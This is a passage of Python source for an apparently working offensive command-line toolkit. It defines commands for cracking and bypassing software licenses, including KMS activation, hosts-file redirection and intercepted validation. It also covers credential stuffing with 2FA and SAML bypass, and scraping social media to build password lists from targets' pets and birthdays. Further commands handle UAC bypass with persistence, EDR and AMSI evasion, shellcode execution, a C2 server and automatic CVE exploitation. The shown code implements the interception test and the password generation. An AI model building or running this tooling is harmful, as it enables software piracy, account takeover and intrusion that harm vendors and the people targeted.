atexit.register(_cleanup_edr_evasion)

def main():
    """Main function to parse arguments and orchestrate the tools."""
    # Load plugins before creating parser
    plugin_manager.load_plugins()
    
    parser = argparse.ArgumentParser(
        description="Unified Toolkit for Application Analysis and License Bypass.",
        formatter_class=argparse.RawTextHelpFormatter,
        epilog=f"""
Examples:
  
  {Fore.CYAN}# 1. Full Analysis of an installed application (finds app, analyzes, generates report)
  python unified_toolkit.py analyze "C:\\Program Files\\SomeApp\\app.exe"
  
  {Fore.CYAN}# 2. Deep Scan a website for license keys
  python unified_toolkit.py scan_web https://example.com --deep
  
  {Fore.CYAN}# 3. Read and display the contents of a generated blueprint file
  python unified_toolkit.py read "analysis_report/blueprint.json"
  
  {Fore.CYAN}# 4. Decode a Base64 string
  python unified_toolkit.py decode "SGVsbG8gV29ybGQ=" --type base64
  
  {Fore.CYAN}# 5. Intercept and bypass online validation for an app
  python unified_toolkit.py intercept https://license.example.com
  
  {Fore.CYAN}# 6. Brute-force a license key for a specific service
  python unified_toolkit.py brute_force adobe --max-attempts 100
  
  {Fore.CYAN}# 7. Analyze a decompiled Android APK folder
  python unified_toolkit.py analyze_apk "D:\\decompiled\\my-app"
  
  {Fore.CYAN}# 8. Scrape social media for a username and generate a password list
  python unified_toolkit.py scrape --username john_doe --generate-passwords
  
  {Fore.CYAN}# 9. (NEW) Run a full-spectrum pwnage workflow against a target
  python unified_toolkit.py pwn https://example.com --full

  {Fore.CYAN}# 10. (NEW) Run a comprehensive system-wide scan for license files
  python unified_toolkit.py scan_all --output system_license_report.json

  {Fore.CYAN}# 11. (NEW) Scan an application for bypass opportunities and tampering vectors
  python unified_toolkit.py bypass_scan "C:\\Program Files\\SomeApp\\app.exe"

  {Fore.CYAN}# 12. (NEW) Show detailed information and code for a specific bypass technique
  python unified_toolkit.py show_technique uac_bypass
  
  {Fore.CYAN}# 13. (NEW) Run unified vendor bypass (Analyze -> Infer -> Exploit)
  python unified_toolkit.py unified_bypass "Wondershare" --exe "C:\\Program Files\\Wondershare\\Filmora\\Filmora.exe" --target "C:\\Program Files\\Wondershare\\Filmora"

"""
    )

    subparsers = parser.add_subparsers(dest='command', required=True, help='Available commands')
    
    # Make subparsers available for plugins and register them
    parser.subparsers = subparsers
    plugin_manager.register_plugins(parser)

    # --- Analyze Command (from universal_app_analyzer.py) ---
    parser_analyze = subparsers.add_parser('analyze', help='Analyze a local app or URL for licenses, certs, and dependencies.')
    parser_analyze.add_argument('target', nargs='+', help='Path to an executable, app directory, or a URL to analyze. Use quotes if path contains spaces, or just type the path normally.')
    parser_analyze.add_argument('-o', '--output', default='analysis_report', help='Output directory for reports.')
    parser_analyze.add_argument('--model', default='llama3', help='Ollama model for AI analysis (default: llama3). Run "ollama list" to see available models.')
    parser_analyze.add_argument('--no-copy', action='store_true', help='Do not copy found license files.')
    parser_analyze.add_argument('--drives', nargs='+', default=['C:', 'D:'], help='Drives to search for executables.')

    # --- Scan Web Command (from enhanced_license_scanner.py) ---
    parser_scan_web = subparsers.add_parser('scan_web', help='Scan a website for gaming and application license keys.')
    parser_scan_web.add_argument('url', help='Starting URL to scan.')
    parser_scan_web.add_argument('--deep', action='store_true', help='Perform a deep crawl.')
    # --- Scan Command (from drive_license_scanner.py) ---
    parser_scan_web = subparsers.add_parser('scan', help='Scan local drives or a website for license keys.')
    scan_group = parser_scan_web.add_mutually_exclusive_group(required=True)
    scan_group.add_argument('--url', help='Starting URL to scan for licenses.')
    scan_group.add_argument('--drives', nargs='+', help='Drives to scan for license files (e.g., C: D:).')
    parser_scan_web.add_argument('--crawl-depth', type=int, default=1, help='Crawler depth for deep scan.')
    parser_scan_web.add_argument('-o', '--output', help='Output JSON file name.')

    # --- Intercept Command (from universal_license_bypass.py) ---
    parser_intercept = subparsers.add_parser('intercept', help='Intercept online license validation for a domain.')
    parser_intercept.add_argument('url', help='The validation URL or domain to intercept (e.g., license.example.com).')

    # --- Read Command (from blueprint_codereader.py) ---
    parser_read = subparsers.add_parser('read', help='Read and parse a blueprint or other supported file.')
    parser_read.add_argument('filepath', help='Path to the file to read (e.g., blueprint.json).')
    parser_read.add_argument('--analyze-keys', action='store_true', help='Automatically find and analyze license keys within the blueprint.')

    # --- Decode Command (from blueprint_codereader.py) ---
    parser_decode = subparsers.add_parser('decode', help='Decode a string from various formats (base64, hex, etc.).')
    parser_decode.add_argument('data', help='The string data to decode.')
    parser_decode.add_argument('--type', choices=['binary', 'hex', 'base64', 'octal', 'ascii', 'url'], help='The format to decode from. If omitted, auto-detects.')

    # --- Encode Command (from blueprint_codereader.py) ---
    parser_encode = subparsers.add_parser('encode', help='Encode a string into various formats.')
    parser_encode.add_argument('data', help='The string data to encode.')
    parser_encode.add_argument('--type', required=True, choices=['binary', 'hex', 'base64', 'octal', 'ascii', 'url'], help='The format to encode to.')

    # --- Hash Command (from blueprint_codereader.py) ---
    parser_hash = subparsers.add_parser('hash', help='Calculate the hash of a string.')
    parser_hash.add_argument('data', help='The string data to hash.')
    parser_hash.add_argument('--algorithm', default='sha256', choices=['md5', 'sha1', 'sha256', 'sha512'], help='The hashing algorithm to use.')


    # --- Brute-force Command (from universal_license_bypass.py) ---
    parser_brute = subparsers.add_parser('brute_force', help='Brute-force license keys for a service.')
    parser_brute.add_argument('service', choices=['steam', 'adobe', 'microsoft', 'autodesk', 'generic'], help='The service to target.')
    parser_brute.add_argument('--max-attempts', type=int, default=50, help='Maximum number of attempts.')

    # --- Analyze APK Command (from universal_license_bypass.py) ---
    parser_apk = subparsers.add_parser('analyze_apk', help='Analyze a decompiled APK folder for bypass points.')
    parser_apk.add_argument('path', help='Path to the decompiled APK directory.')

    # --- Scrape Command (from social_media_scraper.py) ---
    parser_scrape = subparsers.add_parser('scrape', help='Scrape social media or websites for credentials and data.')
    scrape_group = parser_scrape.add_mutually_exclusive_group(required=True)
    scrape_group.add_argument('--social-pick', help='target what social media to attack.') 
    scrape_group.add_argument('--username', help='Target username to search on social media.')
    scrape_group.add_argument('--email', help='Target email address to search.')
    scrape_group.add_argument('--url', help='Target URL to deep scrape.')
    
    parser_scrape.add_argument('--depth', type=int, default=3, help="Crawling depth for website scraping.")
    parser_scrape.add_argument('--fast-mode', action='store_true', help="Run in a faster, less thorough mode.")
    parser_scrape.add_argument('--generate-passwords', action='store_true', help="Generate a targeted password list after scraping.")
    parser_scrape.add_argument('--ai-provider', choices=['ollama', 'gemini'], default='ollama', help="Preferred AI provider for analysis.")
    # --- NEW: Add SpiderFoot integration flag ---
    parser_scrape.add_argument('--credential-stuff', help='URL of a login page to test credentials against.')
    parser_scrape.add_argument('--stuff-workers', type=int, default=50, help='Number of concurrent workers for credential stuffing.')
    parser_scrape.add_argument('--stuff-proxies', nargs='+', help="Proxy list for credential stuffing")
    parser_scrape.add_argument('--spiderfoot', action='store_true', help="Enable SpiderFoot OSINT integration for enhanced reconnaissance.")

    # --- NEW: Credential Stuffing Command ---
    parser_stuff = subparsers.add_parser('stuff', help='Run credential stuffing attacks with 2FA/OAuth/SAML bypass.')
    parser_stuff.add_argument('target_url', help='The login URL to target.')
    parser_stuff.add_argument('--harvest-file', help='Path to a JSON file with harvested credentials (from `scrape` command).')
    parser_stuff.add_argument('--creds-file', help='Alias for --harvest-file.')
    parser_stuff.add_argument('--usernames', nargs='+', help='A list of usernames to test.')
    parser_stuff.add_argument('--passwords', nargs='+', help='A list of passwords to test.')
    parser_stuff.add_argument('--workers', type=int, default=80, help='Number of concurrent workers.')
    parser_stuff.add_argument('--proxy-list', nargs='+', help='List of proxies to use.')
    parser_stuff.add_argument('--no-2fa-bypass', dest='enable_2fa_bypass', action='store_false', help='Disable 2FA bypass attempts.')
    parser_stuff.add_argument('--no-oauth-bypass', dest='enable_oauth_bypass', action='store_false', help='Disable OAuth bypass attempts.')
    parser_stuff.add_argument('--no-saml-bypass', dest='enable_saml_bypass', action='store_false', help='Disable SAML bypass attempts.')
    parser_stuff.add_argument('--no-oidc-bypass', dest='enable_oidc_bypass', action='store_false', help='Disable OIDC bypass attempts.')

    # --- NEW: Pwn Command (The "Next Level" Workflow) ---
    parser_pwn = subparsers.add_parser('pwn', help='Execute a full-spectrum offensive security workflow against a target.')
    parser_pwn.add_argument('target', nargs='?', help='The target for the workflow (URL, email, or username). Required unless --market-scan is used.')
    parser_pwn.add_argument('--full', action='store_true', help='Run all phases: recon, vulnerability scanning, and exploitation.')
    parser_pwn.add_argument('--recon-only', action='store_true', help='Only perform the reconnaissance and analysis phase.')
    parser_pwn.add_argument('--market-scan', action='store_true', help='Perform crypto market analysis (arbitrage, pump-and-dump).')
    parser_pwn.add_argument('--symbol', help='Crypto symbol for market analysis (e.g., BTC/USDT).')
    parser_pwn.add_argument('--exchanges', nargs='+', help='List of exchanges for market analysis (e.g., binance bybit coinbase).')
    # --- NEW: Add credential stuffing arguments to the pwn command ---
    parser_pwn.add_argument('--c2-host', default='127.0.0.1', help='C2 server host for the master controller.')
    parser_pwn.add_argument('--c2-port', type=int, default=4444, help='C2 server port.')

    # --- NEW: Interactive Command (from gentle_bypass_controller.py) ---
    parser_interactive = subparsers.add_parser('interactive', help='Run a user-friendly, interactive bypass session.')
    parser_interactive.set_defaults(func=handle_interactive_mode)

    # --- NEW: KMS Activation Command (from universal_license_bypass.py) ---
    parser_kms = subparsers.add_parser('activate_kms', help='Run the powerful KMS Activator for Windows and Office.')
    parser_kms.add_argument('--windows', action='store_true', help='Activate Windows.')
    parser_kms.add_argument('--office', action='store_true', help='Activate Office.')
    parser_kms.add_argument('--product', help='Specify a GVLK product key name (e.g., windows_11_pro).')
    parser_kms.set_defaults(func=handle_kms_activation)

    parser_pwn.add_argument('--stuff-url', help='After recon, perform credential stuffing against this login URL.')
    parser_pwn.add_argument('--stuff-workers', type=int, default=50, help="Number of workers for credential stuffing (default: 50)")
    parser_pwn.add_argument('--stuff-proxies', nargs='+', help="Proxy list for credential stuffing")
    parser_pwn.add_argument('--model', default='llama3', help='Ollama model for AI analysis (default: llama3).')

    # --- NEW: Scan All Command (from enhanced_license_scanner.py) ---
    parser_scan_all = subparsers.add_parser('scan_all', help='Perform a comprehensive system-wide scan for license files.')
    parser_scan_all.add_argument('-o', '--output', help='Output JSON file name for the report.')
    parser_scan_all.add_argument('--workers', type=int, default=10, help='Number of concurrent workers for the scan.')
    parser_scan_all.add_argument('--timeout', type=int, default=120, help='Scan timeout in seconds.')

    # --- NEW: Bypass Scan Command (from tamper_detection_engine.py) ---
    parser_bypass = subparsers.add_parser('bypass_scan', help='Scan an application for bypass opportunities and tampering vectors.')
    parser_bypass.add_argument('target', help='Path to an executable or application directory to analyze for bypass vectors.')
    parser_bypass.add_argument('-o', '--output', default='pull_reports', help='Output directory for the bypass scan report.')

    # --- NEW: Show Technique Command (from knowledge base) ---
    parser_show = subparsers.add_parser('show_technique', help='Display detailed information about a specific bypass technique.')
    parser_show.add_argument('technique', choices=BYPASS_TECHNIQUES.keys(), help='The name of the technique to display.')

    # --- NEW: Verify Command ---
    parser_verify = subparsers.add_parser('verify', help='Verify the integrity of toolkit modules.')
    parser_verify.add_argument('--update', action='store_true', help='Update the integrity baseline hash file.')

    
    # --- NEW: Unified Vendor Bypass Command ---
    parser_unified = subparsers.add_parser('unified_bypass', help='Run unified vendor bypass (Analyze -> Infer -> Exploit).')
    parser_unified.add_argument('vendor', help='Vendor name for analysis (e.g., "Wondershare").')
    parser_unified.add_argument('--exe', help='Path to the main executable for binary analysis.')
    parser_unified.add_argument('--apk', help='Path to the APK for decompilation.')
    parser_unified.add_argument('--target', help='Path to the installed application directory for file scanning.')

    # --- NEW: UAC Bypass Command --- (skip if plugin already provides it)
    if 'uac_bypass' not in plugin_manager.plugins:
        parser_uac = subparsers.add_parser('uac_bypass', help='Bypass UAC using trusted binaries for privilege escalation.')
        parser_uac.add_argument('--method', choices=['fodhelper', 'cmstp', 'eventvwr', 'sdclt'], 
                              default='fodhelper', help='UAC bypass method to use.')
        parser_uac.add_argument('--payload', required=True, help='Path to payload (.exe or .py)')
        parser_uac.add_argument('--persist', action='store_true', help='Install persistence via scheduled task')
        parser_uac.add_argument('--stealth', action='store_true', help='Enable stealth mode (AMSI/ETW bypass)')
    
    # --- NEW: Payload Generator Command ---
    parser_payload = subparsers.add_parser('payload', help='Generate and execute shellcode payloads.')
    payload_subparsers = parser_payload.add_subparsers(dest='payload_command', required=True)
    
    parser_payload_gen = payload_subparsers.add_parser('generate', help='Generate shellcode from executable')
    parser_payload_gen.add_argument('exe_path', help='Path to executable to convert to shellcode')
    parser_payload_gen.add_argument('-o', '--output', default='shellcode.bin', help='Output shellcode file')
    parser_payload_gen.add_argument('--donut', action='store_true', help='Use Donut for shellcode generation')
    
    parser_payload_exec = payload_subparsers.add_parser('execute', help='Execute shellcode in memory')
    parser_payload_exec.add_argument('shellcode_path', help='Path to shellcode file')
    parser_payload_exec.add_argument('--method', choices=['direct', 'uac', 'inject'], default='direct',
                                    help='Execution method')
    
    # --- NEW: Dashboard Command (TUI) ---
    parser_dashboard = subparsers.add_parser('dashboard', help='Launch interactive TUI dashboard.')
    parser_dashboard.add_argument('--target', help='Pre-load target for dashboard')
    
    # --- NEW: C2 Command ---
    parser_c2 = subparsers.add_parser('c2', help='Start C2 server for covert communication.')
    parser_c2.add_argument('c2_command', choices=['start', 'stop', 'status'], help='C2 command')
    parser_c2.add_argument('--domain', help='Domain for DNS-based C2')
    parser_c2.add_argument('--type', choices=['dns', 'https', 'websocket'], default='dns', help='C2 channel type')
    parser_c2.add_argument('--port', type=int, default=53, help='C2 server port')
    
    # --- NEW: Exploit Command (CVE/Exploit-DB) ---
    parser_exploit = subparsers.add_parser('exploit', help='Auto-exploit from CVE or Exploit-DB ID.')
    parser_exploit.add_argument('cve_or_id', help='CVE ID (e.g., CVE-2024-12345) or Exploit-DB ID')
    parser_exploit.add_argument('--target', required=True, help='Target IP/hostname')
    parser_exploit.add_argument('--port', type=int, help='Target port')
    parser_exploit.add_argument('--auto', action='store_true', help='Auto-patch and execute exploit')
    
    # --- NEW: Report Command (MITRE ATT&CK) ---
    parser_report = subparsers.add_parser('report', help='Generate MITRE ATT&CK mapped reports.')
    parser_report.add_argument('--format', choices=['html', 'pdf', 'json'], default='html', help='Report format')
    parser_report.add_argument('--input', help='Input JSON file from pwn/scan operations')
    parser_report.add_argument('-o', '--output', help='Output file path')
    parser_report.add_argument('--mitre', action='store_true', default=True, help='Include MITRE ATT&CK mapping')
    
    # --- NEW: Download Command ---
    parser_download = subparsers.add_parser('download', help='Download a file from a URL.')
    parser_download.add_argument('url', help='URL of the file to download.')
    parser_download.add_argument('-o', '--output', help='Output file path (including filename). If not provided, uses the filename from the URL.')
    parser_download.add_argument('--silent', action='store_true', help='Suppress download progress and non-error output.')

    # --- NEW: Add Key Command ---
    parser_add_key = subparsers.add_parser('add_key', help='Add a new valid license key to the database.')
    parser_add_key.add_argument('service', help='The service name (e.g., adobe, wondershare).')
    parser_add_key.add_argument('key', help='The license key to add.')


    # --- NEW: Setup Command ---
    parser_setup = subparsers.add_parser('setup', help='Download and set up required external tools.')
    parser_setup.add_argument(
        'tool',
        nargs='?',
        choices=['amtemu', 'all'],
        default='all',
        help='Specific tool to set up (default: all). Currently supports: amtemu'
    )
    parser_setup.add_argument(
        '--force',
        action='store_true',
        help='Force download even if the file already exists.'
    )
    parser_setup.add_argument(
        '--url',
        help='Override the default download URL for the tool.'
    )

    # --- NEW: Global Stealth Flag ---
    # This was previously defined but let's ensure it's here.
    # It's better to have it as a global argument for all commands.
    # Check if it's already added to avoid duplication.
    stealth_exists = False
    for action in parser._actions:
        if action.option_strings and '--stealth' in action.option_strings:
            stealth_exists = True
            break
    
    if not stealth_exists:
        parser.add_argument(
            '--stealth',
            action='store_true',
            help='Enable stealth mode (AMSI/ETW bypass, proxy rotation) for all relevant commands.'
        )

    try:
        args = parser.parse_args()
    except SystemExit:
        # If argument parsing fails, provide helpful guidance for paths with spaces
        print(f"\n{Fore.YELLOW}Tip: If your path contains spaces, wrap it in quotes:{Style.RESET_ALL}")
        print(f"  {Fore.CYAN}python unified_toolkit.py analyze \"C:\\Program Files\\SomeApp\\app.exe\"{Style.RESET_ALL}")
        print(f"  {Fore.CYAN}python unified_toolkit.py analyze 'C:\\Program Files\\SomeApp\\app.exe'{Style.RESET_ALL}\n")
        sys.exit(1)
    
    print_banner()

    # --- NEW: Global Stealth Mode Activation ---
    if hasattr(args, 'stealth') and args.stealth and EDR_AVAILABLE:
        EDREvasion.enable_stealth_mode()

    # --- Command Orchestration ---
    if args.command == 'analyze':
        # Join target parts (handles paths with spaces that were split)
        if hasattr(args, 'target'):
            if isinstance(args.target, list):
                # For analyze, it expects a single path. Join if it was split.
                args.target = ' '.join(args.target) if args.target else None
        print(f"{Fore.GREEN}[*] Initializing Universal App Analyzer for target: {args.target}{Style.RESET_ALL}\n")
        # Call the main function from the analyzer module
        sys.argv = ['universal_app_analyzer.py', args.target, '-o', args.output] # Simulate CLI call
        if analyzer_main:
            analyzer_main()
        else:
            print(f"{Fore.RED}[!] analyzer_main not available{Style.RESET_ALL}")
    elif args.command == 'scan_web':
        print(f"{Fore.GREEN}[*] Initializing Enhanced License Scanner for URL: {args.url}{Style.RESET_ALL}\n")
        scanner = EnhancedLicenseScanner(args.url)
        if args.deep:
            print(f"[*] Starting DEEP scan (Depth: {args.crawl_depth})")
            scanner.run_scrapy_crawler(args.url, crawl_depth=args.crawl_depth)
    elif args.command == 'scan':
        if not LICENSE_SCANNER_AVAILABLE:
            print(f"{Fore.RED}[!] License Scanner module not available. Please check installation.{Style.RESET_ALL}")
            return

        scanner = DriveLicenseScanner(drives=args.drives, stealth=args.stealth)
        if args.url:
            print(f"{Fore.GREEN}[*] Initializing Web License Scanner for URL: {args.url}{Style.RESET_ALL}\n")
            asyncio.run(scanner.scan_web(args.url, depth=args.crawl_depth))
        else:
            print("[*] Starting QUICK scan...")
            content = scanner.fetch_url_content(args.url)
            if content:
                analysis = scanner.analyze_content(args.url, content)
                if analysis and analysis.get('keys_found'):
                    scanner.results.append(analysis)
        print(f"{Fore.GREEN}[*] Initializing Drive License Scanner for drives: {args.drives}{Style.RESET_ALL}\n")
        results = asyncio.run(scanner.run_full_scan())
        if arpgs.output:
            scanner.save_results(args.output)
        scanner.print_summary()
        if args.output:
            scanner.save_detailed_report(results['findings'], results['scan_time'])

    elif args.command == 'intercept':
        print(f"{Fore.GREEN}[*] Initializing Universal License Bypass for interception...{Style.RESET_ALL}\n")
        bypass_tool = UniversalLicenseBypass()
        intercept_result = bypass_tool.intercept_online_validation(args.url)
        
        # --- NEW: Automated Interception Testing ---
        if intercept_result.get('intercepted') and intercept_result.get('proxy_port'):
            print(f"\n{Fore.CYAN}--- AUTOMATED INTERCEPTION TESTING ---{Style.RESET_ALL}")
            
            async def test_interception():
                from playwright.async_api import async_playwright
                import requests
                
                proxy_port = intercept_result.get('proxy_port')
                domain = intercept_result.get('target_url', args.url)
                
                # Extract domain from URL if needed
                from urllib.parse import urlparse
                parsed = urlparse(domain if domain.startswith('http') else f'https://{domain}')
                target_domain = parsed.netloc or domain
                target_url = parsed.geturl() if parsed.scheme else f'https://{domain}'
                
                print(f"{Fore.MAGENTA}[*] Testing SSL interception via proxy on port {proxy_port}...{Style.RESET_ALL}")
                
                # Test 1: Use Playwright to connect through the proxy
                try:
                    async with async_playwright() as p:
                        browser = await p.chromium.launch(headless=True)
                        context = await browser.new_context(
                            proxy={"server": f"http://127.0.0.1:{proxy_port}"},
                            ignore_https_errors=True  # Accept self-signed certs
                        )
                        page = await context.new_page()
                        
                        print(f"  [*] Connecting to {target_url} through proxy...")
                        await page.goto(target_url, wait_until='domcontentloaded', timeout=15000)
                        
                        # Check if we're seeing the MITM proxy response
                        page_content = await page.content()
                        if '127.0.0.1' in page_content or 'localhost' in page_content.lower():
                            print(f"  {Fore.GREEN}[+] Proxy interception confirmed - seeing local proxy response{Style.RESET_ALL}")
                        else:
                            print(f"  {Fore.YELLOW}[!] Proxy may not be intercepting correctly{Style.RESET_ALL}")
                        
                        await browser.close()
                except Exception as e:
                    print(f"  {Fore.YELLOW}[!] Playwright test failed: {e}{Style.RESET_ALL}")
                
                # Test 2: Send simulated POST request with fake license key
                print(f"\n  [*] Sending simulated license validation POST request...")
                try:
                    # Construct validation endpoint (common patterns)
                    validation_endpoints = [
                        f"{target_url}/api/validate",
                        f"{target_url}/api/license/validate",
                        f"{target_url}/license/validate",
                        f"{target_url}/validate",
                        f"https://{target_domain}/api/validate"
                    ]
                    
                    fake_license_key = "TEST-LICENSE-KEY-12345-FAKE"
                    
                    for endpoint in validation_endpoints:
                        try:
                            response = requests.post(
                                endpoint,
                                json={"license_key": fake_license_key, "product_id": "test"},
                                proxies={"http": f"http://127.0.0.1:{proxy_port}", "https": f"http://127.0.0.1:{proxy_port}"},
                                verify=False,  # Accept self-signed cert
                                timeout=5
                            )
                            
                            print(f"  {Fore.GREEN}[+] POST to {endpoint}: Status {response.status_code}{Style.RESET_ALL}")
                            
                            # Check for spoofed success response
                            if response.status_code == 200:
                                response_data = response.json() if response.headers.get('content-type', '').startswith('application/json') else response.text
                                if any(keyword in str(response_data).lower() for keyword in ['valid', 'active', 'perpetual', 'success', '200']):
                                    print(f"  {Fore.GREEN}[+] Spoofed validation response detected: {str(response_data)[:100]}...{Style.RESET_ALL}")
                                    intercept_result['interception_tested'] = True
                                    intercept_result['spoofed_response'] = str(response_data)[:500]
                                    break
                        except requests.exceptions.RequestException as e:
                            continue
                except Exception as e:
                    print(f"  {Fore.YELLOW}[!] POST test failed: {e}{Style.RESET_ALL}")
                
                # Test 3: DNS/Hosts File Persistence Check
                print(f"\n  [*] Verifying DNS/Hosts file persistence...")
                try:
                    hosts_file = r"C:\Windows\System32\drivers\etc\hosts" if sys.platform == 'win32' else "/etc/hosts"
                    
                    if os.path.exists(hosts_file):
                        with open(hosts_file, 'r', encoding='utf-8', errors='ignore') as f:
                            hosts_content = f.read()
                            
                        if target_domain in hosts_content and '127.0.0.1' in hosts_content:
                            print(f"  {Fore.GREEN}[+] Hosts file redirection confirmed: {target_domain} -> 127.0.0.1{Style.RESET_ALL}")
                            intercept_result['hosts_file_persistent'] = True
                        else:
                            print(f"  {Fore.YELLOW}[!] Hosts file redirection not found{Style.RESET_ALL}")
                            intercept_result['hosts_file_persistent'] = False
                    
                    # Check DNS cache flush
                    print(f"  [*] Flushing DNS cache to ensure persistence...")
                    bypass_tool.online_validator.flush_dns_cache()
                    print(f"  {Fore.GREEN}[+] DNS cache flushed{Style.RESET_ALL}")
                    
                except Exception as e:
                    print(f"  {Fore.YELLOW}[!] DNS persistence check failed: {e}{Style.RESET_ALL}")
            
            # Run async interception tests
            asyncio.run(test_interception())
            
            print(f"\n{Fore.GREEN}{'='*60}")
            print(f"INTERCEPTION TESTING COMPLETE")
            print(f"{'='*60}{Style.RESET_ALL}")
            if intercept_result.get('interception_tested'):
                print(f"{Fore.GREEN}[+] Interception verified and working{Style.RESET_ALL}")
            print(f"{Fore.YELLOW}Interception is active. Keep this terminal open. Press Ctrl+C to stop the proxy and clean up.{Style.RESET_ALL}")
        else:
            print(f"\n{Fore.YELLOW}[!] Interception setup incomplete. Manual testing may be required.{Style.RESET_ALL}")
        
        try:
            # Keep the main thread alive to let the background proxy run
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            print(f"\n{Fore.RED}Interception stopped by user.{Style.RESET_ALL}")

    elif args.command == 'brute_force':
        print(f"{Fore.GREEN}[*] Initializing Universal License Bypass for brute-force attack...{Style.RESET_ALL}\n")
        bypass_tool = UniversalLicenseBypass()
        
        # --- NEW: Dynamic OSINT-Based Password Dictionary Tuning ---
        print(f"{Fore.CYAN}[*] Checking for OSINT data to enhance password dictionary...{Style.RESET_ALL}")
        
        # Look for recent social media scrape results
        import glob
        scraper_files = glob.glob("pull_reports/social_scrape_*.json")
        osint_data = {}
        
        if scraper_files:
            latest_scrape = max(scraper_files, key=os.path.getctime)
            with open(latest_scrape, 'r') as f:
                scrape_data = json.load(f)
                
                # Extract OSINT data
                osint_data = {
                    'usernames': [u.get('username', '') if isinstance(u, dict) else u for u in scrape_data.get('usernames', [])],
                    'emails': [e.get('email', '') if isinstance(e, dict) else e for e in scrape_data.get('emails', [])],
                    'names': scrape_data.get('names', []),
                    'locations': scrape_data.get('locations', []),
                    'interests': scrape_data.get('interests', []),
                    'birthdays': scrape_data.get('birthdays', []),
                    'family_names': scrape_data.get('family_names', []),
                    'keywords': [k.get('keyword', '') if isinstance(k, dict) else k for k in scrape_data.get('keywords', [])],
                    'phone_numbers': [p.get('number', '') if isinstance(p, dict) else p for p in scrape_data.get('phone_numbers', [])]
                }
                
                print(f"{Fore.GREEN}[+] Found OSINT data: {len(osint_data['usernames'])} usernames, {len(osint_data['emails'])} emails, {len(osint_data['keywords'])} keywords{Style.RESET_ALL}")
                
                # Generate custom password dictionary based on OSINT
                custom_passwords = []
                
                # Extract pet names from keywords (common password hints)
                pet_keywords = [kw for kw in osint_data['keywords'] if any(pet in kw.lower() for pet in ['dog', 'cat', 'pet', 'buddy', 'max', 'luna'])]
                
                # Generate passwords combining OSINT data with year 2025
                year = "2025"
                
                for username in osint_data['usernames'][:10]:  # Limit to avoid too many combinations
                    custom_passwords.extend([
                        f"{username}{year}",
                        f"{year}{username}",
                        f"{username}!{year}",
                        f"{username}@{year}",
                        f"{username}#{year}",
                    ])
                
                for keyword in osint_data['keywords'][:10]:
                    if len(keyword) > 3:  # Skip short keywords
                        custom_passwords.extend([
                            f"{keyword}{year}",
                            f"{year}{keyword}",
                            f"{keyword}!{year}",
                        ])
                
                for pet in pet_keywords[:5]:
                    custom_passwords.extend([
                        f"{pet}{year}",
                        f"{year}{pet}",
                        f"{pet}!{year}",
                    ])
                
                # Extract birthdays for password generation
                for birthday in osint_data['birthdays'][:5]:
                    if birthday:
                        # Format: YYYY-MM-DD or similar
                        birth_year = re.search(r'\d{4}', str(birthday))
                        if birth_year:
                            year_part = birth_year.group()
                            for username in osint_data['usernames'][:3]:
                                custom_passwords.extend([
                                    f"{username}{year_part}",
                                    f"{year_part}{username}",
                                ])
                
                print(f"{Fore.GREEN}[+] Generated {len(custom_passwords)} custom passwords from OSINT data{Style.RESET_ALL}")
                
                # Inject custom passwords into the brute force attack
                # We need to modify the password generator to accept custom words
                if hasattr(bypass_tool, 'password_generator'):
                    # Store custom passwords for use in brute force
                    bypass_tool.custom_osint_passwords = custom_passwords[:50]  # Limit to 50
                    print(f"{Fore.CYAN}[*] Custom OSINT passwords loaded into brute-force engine{Style.RESET_ALL}")
        else:
            print(f"{Fore.YELLOW}[!] No OSINT data found. Using standard password dictionary.{Style.RESET_ALL}")
        
        bypass_tool.brute_force_license_key(args.service, max_attempts=args.max_attempts)

    elif args.command == 'analyze_apk':
        print(f"{Fore.GREEN}[*] Initializing Universal License Bypass for APK analysis...{Style.RESET_ALL}\n")
        bypass_tool = UniversalLicenseBypass(target_path=args.path)
        bypass_tool.analyze_decompiled_apk(args.path)

    elif args.command == 'read':
        print(f"{Fore.GREEN}[*] Initializing Blueprint Reader for: {args.filepath}{Style.RESET_ALL}\n")
        try:
            with open(args.filepath, 'r', encoding='utf-8') as f:
                data = json.load(f)
        except (FileNotFoundError, json.JSONDecodeError) as e:
            print(f"{Fore.RED}Error reading blueprint file: {e}{Style.RESET_ALL}")
            return

        if not args.analyze_keys:
            print(json.dumps(data, indent=2, default=str))
            return

        print(f"{Fore.CYAN}--- Blueprint Key Analysis ---{Style.RESET_ALL}")
        licenses_section = data.get('licenses', [])
        if not licenses_section:
            print(f"{Fore.YELLOW}No 'licenses' section found in the blueprint.{Style.RESET_ALL}")
            return

        bypass_tool = UniversalLicenseBypass()
        keys_found = 0

        for i, license_info in enumerate(licenses_section):
            content = license_info.get('content_excerpt', '')
            file_path = license_info.get('file', 'N/A')
            print(f"\n{Style.BRIGHT}Analyzing License #{i+1} from: {os.path.basename(file_path)}{Style.RESET_ALL}")
            print(f"  {Fore.WHITE}Content: {content.strip().replace(os.linesep, ' | ')}{Style.RESET_ALL}")

            # Regex to find key-value pairs and standalone keys
            key_patterns = [
                r'([A-Z0-9]{4,6}-[A-Z0-9]{4,6}-[A-Z0-9]{4,6}-[A-Z0-9]{4,6})', # Generic key format
                r'(?:key|serial|token|license)\s*[:=]\s*([A-Za-z0-9\-_]+)' # key = value
            ]
            
            for pattern in key_patterns:
                matches = re.findall(pattern, content, re.IGNORECASE)
                for key in matches:
                    if len(key) > 5: # Filter out simple flags like '1' or 'true'
                        keys_found += 1
                        print(f"  {Fore.MAGENTA}--> Found potential key: {key}{Style.RESET_ALL}")
                        print(f"  {Fore.CYAN}    Attempting online validation...{Style.RESET_ALL}")
                        validation_result = bypass_tool.validate_license_online(key, service="generic")
                        print(f"  {Fore.GREEN if validation_result.get('valid') else Fore.YELLOW}    Validation Result: {'Valid' if validation_result.get('valid') else 'Invalid/Unknown'}{Style.RESET_ALL}")
        
        if keys_found == 0:
            print(f"\n{Fore.YELLOW}No distinct license keys found in the blueprint's license section.{Style.RESET_ALL}")

    elif args.command == 'decode':
        print(f"{Fore.GREEN}[*] Initializing Code Transformer to decode data...{Style.RESET_ALL}\n")
        if args.type == 'url':
            decoded_string = urllib.parse.unquote(args.data)
            result = {"input": args.data, "decoded": decoded_string, "format": "url"}
        else:
            transformer = CodeTransformer()
            if args.type:
                method = getattr(transformer, f"{args.type}_to_text", None) or getattr(transformer, f"{args.type}_decode", None)
                result = method(args.data) if method else {"error": "Invalid decode type"}
            else:
                result = transformer.detect_and_decode(args.data)
        print(json.dumps(result, indent=2))

    elif args.command == 'encode':
